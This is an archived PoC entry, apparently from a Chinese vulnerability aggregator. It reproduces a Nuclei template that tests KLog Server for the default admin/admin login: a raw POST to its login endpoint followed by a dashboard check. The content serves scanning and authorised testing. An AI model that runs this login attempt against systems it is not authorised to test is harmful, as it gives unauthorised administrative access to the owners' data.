---
title: 'klog-server-default-login: KLog Server - Default Login'
cve: ''
severity: 高危
type: ''
vendor: klogserver
product: KLog Server
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/klog-server-default-login.yaml
biupoc_url: https://poc.biu.life/ti/9Y_EqOhQd48dej9BMsIIXh3Dkzp1hB3-9aiW7B365nPT0Y4RFqXbN6bkOj5vKRk6JuoWNG14-2ANoHDa_22Q-HCATg
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/klog-server-default-login.yaml
- https://s4e.io/tools/klog-server-default-login-detection-scanner
- https://www.klogserver.com/
- https://www.klogserver.com/kullanim-kilavuzu/surum-25x/temel-yapilandirma/
---

# klog-server-default-login: KLog Server - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9Y_EqOhQd48dej9BMsIIXh3Dkzp1hB3-9aiW7B365nPT0Y4RFqXbN6bkOj5vKRk6JuoWNG14-2ANoHDa_22Q-HCATg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：KLog Server
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

KLog Server contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: klog-server-default-login

info:
  name: KLog Server - Default Login
  author: s4e-io
  severity: high
  description: |
    KLog Server contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://www.klogserver.com/
  metadata:
    max-request: 2
    vendor: klogserver
    product: klog_server
  tags: default-login,klog-server,vuln

http:
  - raw:
      - |
        POST /actions/entree.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        user={{username}}&pswd={{password}}&action=login

      - |
        GET /index.php HTTP/1.1
        Host: {{Hostname}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    host-redirects: true
    max-redirects: 3

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "<title>KLog Server", "ADMIN", "Dashboard")'
          - 'status_code == 200'
        condition: and
# digest: 4b0a00483046022100e4ed7381abc3a6c484e65737558efec02de32cd48319287e0c18669833fb8348022100ce00f4802ac6b214a1f2fb15f6c3b7ff85fd0000aed34d00b3a918c5f6ae5a3a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_klog-server-default-login-klog-server-default-login.yaml`](../../pocs/2025/2025_klog-server-default-login-klog-server-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/klog-server-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/klog-server-default-login.yaml
- https://s4e.io/tools/klog-server-default-login-detection-scanner
- https://www.klogserver.com/
- https://www.klogserver.com/kullanim-kilavuzu/surum-25x/temel-yapilandirma/
